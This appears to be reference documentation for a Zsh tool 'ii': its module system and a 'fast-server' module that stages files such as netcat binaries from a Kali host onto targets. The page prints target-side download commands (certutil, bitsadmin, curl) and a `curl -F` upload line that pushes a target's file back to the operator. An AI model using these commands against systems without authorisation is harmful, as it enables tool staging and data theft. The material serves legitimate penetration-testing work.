# Loadable modules

A module is a loadable Zsh feature package stored under `II_MODULE_DIR`,
defaulting to `${II_ROOT}/module`. Modules are public commands owned by the Zsh
runtime; this route never starts the Go combo helper. The first bundled module
is [fast-server](#fast-server).

## Public interface

| Command | Behavior |
| --- | --- |
| `ii m` | Module help (same as `ii m -h`) |
| `ii m -h`, `ii m --help` | Module help via the normal help route |
| `ii ml [PATTERN]` | List modules; `PATTERN` filters names case-insensitively |
| `ii m ls [PATTERN]` | Same listing as `ii ml` |
| `ii m NAME [ARGS...]` | Invoke module `NAME`, passing all remaining arguments through |

`ii m ls` prints two lines per module: the name (blue when colors are enabled)
and its description text. A missing description prints an empty second line.
The name `ls` is reserved for listing. `-h`/`--help` anywhere in the argument
list is owned by ii help routing, not the module.

Status codes: unknown module name, invalid identity, or a missing entry
function return 2 with a stderr diagnostic; a missing module directory returns
1; runtime failures inside a module use the status the module returns.

## Module file contract

| Element | Rule |
| --- | --- |
| Location | `II_MODULE_DIR/NAME.zsh`, one file per module, no subdirectories in v1 |
| Name | `[a-z0-9]+(-[a-z0-9]+)*`; the basename without `.zsh` |
| Identity | First line is exactly `# ii-module: NAME` |
| Description | Optional first `# description:` line inside the leading comment block |
| Entry | Defines function `ii_module_NAME_run()` (dashes become underscores) |

Discovery lists regular, non-hidden `*.zsh` files sorted by name; symlinks and
other file types are ignored. A module loads lazily on first invocation: the
file is sourced once per shell, then the entry function runs in the calling
shell, so variable, cwd, and function changes persist (same ownership model as
ordinary payload execution). External binaries a module needs are checked at
invocation time, not at plugin load.

Persistent module state belongs in files under `$HOME/.config/ii/module/NAME/`,
not in tmux session variables: session `ii_*` values are the shared operational
store and are session-scoped, while module configuration is machine-local.

## fast-server

Fast HTTP file delivery in both directions. `upload` serves a Kali file and
prints the target-side download command; `download` runs `uploadserver` on Kali
and prints the target-side upload command so the target pushes a file back.

```text
ii m fast-server upload   --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N]
ii m fast-server download --shell (cmd|powershell|bash) [--rfile PATH] [--lport N]
```

`--shell` selects the target shell and is required. It chooses the printed
command block, the default `rdir`, and the path-joining style:

| Shell | Printed commands | Default rdir | RFILE join |
| --- | --- | --- | --- |
| `cmd` | certutil, bitsadmin, iwr (via powershell.exe), wget.exe, curl.exe | `%TEMP%` | backslash |
| `powershell` | Invoke-WebRequest, curl.exe | `$env:temp` | backslash, PS-expanding double quotes |
| `bash` | wget, curl | `/tmp` | forward slash |

Variable resolution for `lfile`, `rdir`, and `lport` is explicit flag first,
then the lowercase shell variable, then the live tmux `ii_` value. `lhost`
resolves the same way and is required; a missing `lhost` fails before any port
work. When `rdir` falls back to its shell default, an interactive shell prompts
for confirmation (Enter accepts, typing replaces it); non-interactive shells use
the resolved value without prompting.

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, ports 80 through 84 are probed in order with a real
bind test; the first free port wins. If all five fail, upload reports each port's
reason (in use / permission denied) and returns 1. Binding below 1024 requires
root or `net.ipv4.ip_unprivileged_port_start` at or below the port.

With no `lfile`, an fzf picker opens with two entry kinds: saved bins from
`$HOME/.config/ii/module/fast-server/bins.tsv` (label and path, editable with
`a` add / `e` edit path / `d` delete) and keywords defined in the module
(`nc64`, `nc32`, `kerberoas`). Enter on a keyword runs `locate` over its pattern
and opens a second fzf over the results; the selection becomes `lfile`. `locate`
is a hard dependency for that path.

The server is `python3 -m http.server PORT --bind 0.0.0.0 --directory DIR` in
the foreground, where DIR is the directory containing `lfile`; it serves that
whole directory (with listing) until Ctrl-C. The filename in the URL is
percent-encoded for space, `#`, `?`, and `&`.

### Download

`ii m fast-server download` is the reverse direction: Kali runs `uploadserver`
and the target pushes a file back. `--rfile` is the target file path (flag first,
then the lowercase shell variable, then the live tmux `ii_` value) and is
required; a bare filename is joined with the shell-default dir (`%TEMP%`,
`$env:temp`, or `/tmp`) and confirmed when interactive. The printed command is
`curl.exe -F "files=@<rfile>" <url>/upload` for `cmd`/`powershell` and
`curl -F ...` for `bash`.

The server is `uploadserver PORT --bind 0.0.0.0 --directory <cwd>` in the
foreground, where `<cwd>` is the landing directory; it runs until Ctrl-C. Name
collisions use uploadserver's native auto-rename (`name (1).ext`,
`name (2).ext`); no custom renaming is applied. The module resolves the binary
through `command -v` with a `$HOME/.local/bin` fallback because that location is
not on non-interactive PATHs. Port policy and `lhost` resolution match upload.

On the Kali command line, quote Windows `rfile` values that contain backslashes
(e.g. `--rfile '%TEMP%\x.exe'`) so the shell does not consume them; an unquoted
backslash path can lose its separator and be misread as a bare filename.

Sources: [fast-server module](../src/module/fast-server.zsh),
[contract](../test/contract/fast-server).

## Configuration

| Setting | Default / effect |
| --- | --- |
| `II_MODULE_DIR` | `${II_ROOT}/module`; set before sourcing to use another root. The root is replaced, not merged with the bundled directory. |
| `II_FS_STATE_DIR` | `$HOME/.config/ii/module/fast-server`; fast-server state (bins.tsv). Test hook. |

Sources: [module framework](../src/zsh/lib/ordinary_module.zsh),
[dispatch](../src/zsh/lib/ordinary_runtime.zsh),
[static help](../help/module.txt),
[contract](../test/contract/module).
